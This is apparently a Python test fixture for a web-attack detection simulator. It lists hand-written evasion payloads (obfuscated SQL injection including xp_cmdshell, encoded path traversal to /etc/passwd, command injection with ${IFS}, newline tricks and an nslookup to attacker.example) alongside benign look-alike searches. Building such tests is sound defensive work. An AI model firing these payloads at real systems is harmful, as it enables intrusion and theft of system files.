"""Hand-written requests the simulator never makes, to test the payload rules honestly.

These were written after the rules, and the rules were not changed to fit them.
"""

EVASIONS = [  # (family, decoded query value)
    ("SQL injection", "1/**/UNION/**/SELECT/**/password/**/FROM/**/users"),
    ("SQL injection", "1 uNiOn\nSeLeCt null,null"),
    ("SQL injection", "x' || '1'='1"),
    ("SQL injection", "x' OR 'x' LIKE 'x"),
    ("SQL injection", "admin' /*"),
    ("SQL injection", "1 AND 1=1"),
    ("SQL injection", "1;EXEC xp_cmdshell('dir')"),
    ("SQL injection", "1' AND extractvalue(1,concat(0x7e,version()))-- -"),
    ("path traversal", "..%252f..%252f..%252fetc%252fpasswd"),
    ("path traversal", "..;/..;/..;/etc/passwd"),
    ("path traversal", "%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd"),
    ("path traversal", "/var/www/../../etc/passwd"),
    ("path traversal", "....\\\\....\\\\windows\\\\system32\\\\drivers\\\\etc\\\\hosts"),
    ("command injection", "8.8.8.8;${IFS}cat${IFS}/etc/passwd"),
    ("command injection", "8.8.8.8%0aid"),
    ("command injection", "8.8.8.8|nslookup attacker.example"),
]

BENIGN = [  # real-looking searches and pages that should not be flagged
    "don't stop me now",
    "union select tutorial",
    "what does ../ mean in a path",
    "cat; dog; rabbit names",
    "sleep(8 hours) tracker",
    "Tom & Jerry && friends",
    "/etc/passwd file format explained",
    "1' 2\" pipe size",
    "it's 100% legit",
    "information_schema vs pg_catalog",
]
